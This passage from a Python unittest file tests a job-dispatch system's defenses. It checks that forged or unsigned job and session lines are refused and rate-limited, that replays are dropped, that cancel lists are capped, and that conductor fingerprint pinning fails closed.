    # ----- C2-persist: a restart does not re-arm the refusal limiter ------------------------------------------------

    def test_a_restart_does_not_rearm_the_refusal_rate_limit(self):
        self.assertTrue(bus.append(self.job(job_id="20261209-190000-g00001", sign=False)))
        self.runner().run_once()
        self.assertEqual(1, len(self.states("job-refused")))
        path = os.path.join(self.tmp, runner_mod.SIGNATURE_REFUSALS_FILE)
        self.assertTrue(os.path.isfile(path))
        if os.name != "nt":
            self.assertEqual(0o600, stat.S_IMODE(os.stat(path).st_mode))
        for i in range(3):                                                          # a restart loop
            self.assertTrue(bus.append(self.job(job_id="20261209-190000-g0001%d" % i, sign=False)))
            r = self.runner()
            r.run_once()
        self.assertEqual(1, len(self.states("job-refused")), "a restart re-armed the limiter")
        # the total carries over from the last line (1) plus what this process counted; counts between lines in a
        # process that died are not persisted (that would be a disk write per forged line)
        self.assertEqual(2, r.signature_refusals[("job-queued", "unsigned")])
        r.wall_fn = lambda: r._signature_refusal_last[("job-queued", "unsigned")][0] + \
            runner_mod.SIGNATURE_REFUSAL_EVERY_S + 1
        self.assertTrue(bus.append(self.job(job_id="20261209-190000-g00009", sign=False)))
        r.run_once()
        refused = self.states("job-refused")
        self.assertEqual(2, len(refused))
        self.assertEqual(3, refused[1]["job"]["refused_unverified"])
        self.assertEqual(1, refused[1]["job"]["folded"])

    # ----- the seen-set lookup runs before verify, and a hit only ever drops ----------------------------------------

    def test_a_garbage_signature_copy_of_a_decided_request_drops_without_verifying(self):
        fake, created, records = self.fake_sessions()
        ev = self.session_request("garbled")
        self.assertTrue(bus.append(ev))
        garbage = "-----BEGIN SSH SIGNATURE-----\nAAAA\n-----END SSH SIGNATURE-----"
        calls = []
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            r = self.runner()
            r.tick()
            self.assertEqual(["garbled"], created)
            records["garbled"]["ended_at"] = ids.now()
            replay = json.loads(json.dumps(ev))
            replay["sig"] = garbage
            with self.counting_verify(calls):
                self.assertTrue(r.handle_session_request(replay))
            self.assertEqual([], calls, "a decided payload was verified again")
            self.assertEqual(1, r.replays_dropped)
            self.assertEqual({}, dict((k, v) for k, v in r.signature_refusals.items() if k[0] ==
                                      events.SESSION_REQUEST_STATE), "a replay was counted as a forgery")

            # a MISS is verified exactly as before: the same garbage on an undecided request is a forgery
            other = self.session_request("undecided")
            other["sig"] = garbage
            with self.counting_verify(calls):
                self.assertTrue(r.handle_session_request(other))
            self.assertEqual([events.SESSION_REQUEST_STATE], calls)
        self.assertEqual(["garbled"], created, "a line that did not verify was acted on")
        refusals = self.states("session-refused")
        self.assertEqual(["bad-signature"], [x["sess"].get("signature") for x in refusals])
        self.assertNotIn(remotesig.exec_seen_key(other), remotesig.ExecSeen(self.seen_path()),
                         "a line that did not verify entered the seen-set")


    # ----- review nit h: a forged line first does not block the genuine one; the pending-cancel caps hold --------

    def test_a_forged_session_request_first_does_not_block_the_genuine_one(self):
        fake, created, _records = self.fake_sessions()
        genuine = self.session_request("squatted")
        forged = json.loads(json.dumps(genuine))
        forged["sig"] = "-----BEGIN SSH SIGNATURE-----\nAAAA\n-----END SSH SIGNATURE-----"
        self.assertTrue(bus.append(forged))
        self.assertTrue(bus.append(genuine))
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            self.runner().tick()
        self.assertEqual(["squatted"], created, "a forgery of the same payload poisoned the seen-set")

    def test_the_pending_cancel_list_is_capped_per_job_overall_and_per_line(self):
        def cancel(job_id, pad=0):
            ev = events.job_event("job-cancel-requested", job_id, {"job_id": job_id, "pad": "x" * pad},
                                  "cancel", "conductor")
            return ev
        r = self.runner()
        for _ in range(runner_mod.PENDING_CANCELS_PER_JOB + 3):
            r.handle_cancel(cancel("20261209-190000-h00001"))
        self.assertEqual(runner_mod.PENDING_CANCELS_PER_JOB, len(r._pending_cancels["20261209-190000-h00001"]))
        r.handle_cancel(cancel("20261209-190000-h00002", pad=runner_mod.PENDING_CANCEL_MAX_BYTES))
        self.assertNotIn("20261209-190000-h00002", r._pending_cancels, "an oversized line was kept")
        with mock.patch.object(runner_mod, "PENDING_CANCELS_MAX", 3):
            for i in range(6):
                r.handle_cancel(cancel("20261209-190000-h1000%d" % i))
            self.assertEqual(3, len(r._pending_cancels))
            self.assertIn("20261209-190000-h10005", r._pending_cancels, "the newest is kept, the oldest go")


class DispatchRefusesWhatItCannotSign(td.DispatchTestCase):
    """F9d: an unsignable line is not dispatched: `not-recorded`, and nothing on the bus."""

    def test_an_unsignable_job_is_not_recorded(self):
        with mock.patch.object(remotesig, "sign_exec", return_value="no ssh-keygen to sign with"):
            result = dispatch.place(self.request(), inventory=td.linux_inventory(), auth_check=td.ok_auth)
        self.assertEqual("not-recorded", result["outcome"], result)
        self.assertFalse(result["appended"])
        self.assertIn("could not be signed", result["reason"])
        self.assertNotIn("job-queued", self.states())

    def test_an_unsignable_cancel_is_not_recorded(self):
        with mock.patch.object(remotesig, "sign_exec", return_value="no ssh-keygen to sign with"):
            result = dispatch.cancel("20261208-190000-abcdef")
        self.assertEqual("not-recorded", result["outcome"])
        self.assertNotIn("job-cancel-requested", self.states())


    def test_a_runner_machine_refuses_to_dispatch_instead_of_reporting_queued(self):
        """F7: with a conductor.json this machine is a runner; a line it signed would be queued for nobody."""
        with open(transport.conductor_path(), "w", encoding="utf-8") as f:
            json.dump({"name": "conductor", "host": "10.0.0.1"}, f)
        with self.assertRaises(dispatch.DispatchRefused) as job:
            dispatch.place(self.request(), inventory=td.linux_inventory(), auth_check=td.ok_auth)
        self.assertIn("this machine is a runner", str(job.exception))
        with self.assertRaises(dispatch.DispatchRefused) as cancel:
            dispatch.cancel("20261209-190000-abcdef")
        self.assertIn("this machine is a runner", str(cancel.exception))
        with self.assertRaises(dispatch.DispatchRefused) as sess:
            dispatch.request_session("f7sess", cwd=self.tmp, selectors={"os": "linux"}, inventory=td.linux_inventory())
        self.assertIn("this machine is a runner", str(sess.exception))
        self.assertEqual([], [s for s in self.states() if s in ("job-queued", "job-cancel-requested",
                                                                 "session-requested", "job-unassigned")])
        os.unlink(transport.conductor_path())
        result = dispatch.place(self.request(), inventory=td.linux_inventory(), auth_check=td.ok_auth)
        self.assertNotIn("this machine is a runner", result.get("reason") or "")


class APinIsCheckedLoudly(_State):
    """C4: a runner whose conductor.json pins no fingerprint FAILs preflight and says so at start."""

    def write_conductor(self, record):
        path = transport.conductor_path()
        with open(path, "w", encoding="utf-8") as f:
            json.dump(record, f)
        os.chmod(path, 0o600)

    def test_a_record_without_a_fingerprint_fails_the_conductor_pin_line(self):
        self.write_conductor({"name": "conductor", "host": "10.0.0.1"})
        check = preflight.check_conductor_pin()
        self.assertEqual("conductor-pin", check.name)
        self.assertEqual(preflight.FAIL, check.status)
        self.assertIn("no-pinned-conductor", check.detail)
        self.assertIn(preflight.check_conductor_pin, preflight.CHECKS)

    def test_a_pinned_record_passes(self):
        self.write_conductor({"name": "conductor", "host": "10.0.0.1", "fingerprint": FP_OTHER})
        check = preflight.check_conductor_pin()
        self.assertEqual(preflight.PASS, check.status)
        self.assertIn(FP_OTHER, check.detail)

    def test_the_runner_logs_one_alarm_line_at_start_when_it_pins_nobody(self):
        r = runner_mod.Runner(identity={"fingerprint": FP_RUNNER}, name=RUNNER, bind="127.0.0.1",
                              conductor={"name": "conductor"}, fetch=lambda off: ("", off))
        self.addCleanup(r.stop.set)
        lines = []
        r.log = lines.append
        r.log_exec_pin()
        self.assertEqual(1, len(lines))
        self.assertTrue(lines[0].startswith("ALARM:"), lines)
        self.assertIn("conductor-pin", lines[0])


class TheMirrorImportsNoCommand(tf._MirrorCase):
    """Item 3: a runner's bus is a source of results, never of commands."""

    def test_command_kinds_from_a_runner_are_never_mirrored(self):
        forged = [events.job_event("job-queued", "20261208-190000-cccccc", {"job_id": "20261208-190000-cccccc"},
                                   "forged", "runner/x"),
                  events.session_event(events.SESSION_REQUEST_STATE, "x", "s", {"spec": {}}, "forged", "runner/x"),
                  events.job_event("job-cancel-requested", "20261208-190000-dddddd", {"job_id": "20261208-190000-dddddd"},
                                   "forged", "runner/x")]
        result_line = tf.runner_line("host-a", "a result")
        self.set_origin(forged + [json.loads(result_line) if isinstance(result_line, str) else result_line])
        result = federation.mirror_once(self.peer)
        states = [e.get("state") for e in self.local_events() if e]
        self.assertEqual(3, result.skipped_exec)
        for k in federation.EXEC_KINDS_NEVER_MIRRORED:
            self.assertNotIn(k, states)
        self.assertEqual(1, result.mirrored, "the result line is carried as before")


class TheFingerprintCheckFailsClosed(unittest.TestCase):

    class _Resp(object):
        def __init__(self, headers):
            self.headers = headers

    def test_an_answer_that_names_nobody_is_refused(self):
        with self.assertRaises(transport.WrongPeer):
            transport.check_fingerprint(self._Resp({}), {"fingerprint": FP_RUNNER}, "http://x")

    def test_a_record_that_pins_nobody_is_refused(self):
        with self.assertRaises(transport.WrongPeer):
            transport.check_fingerprint(self._Resp({transport.FINGERPRINT_HEADER: FP_RUNNER}), {"name": "x"}, "http://x")

    def test_another_fingerprint_is_refused_and_the_pinned_one_passes(self):
        with self.assertRaises(transport.WrongPeer):
            transport.check_fingerprint(self._Resp({transport.FINGERPRINT_HEADER: "SHA256:" + "Z" * 43}),
                                        {"fingerprint": FP_RUNNER}, "http://x")
        transport.check_fingerprint(self._Resp({transport.FINGERPRINT_HEADER: FP_RUNNER}), {"fingerprint": FP_RUNNER},
                                    "http://x")


if __name__ == "__main__":
    unittest.main()
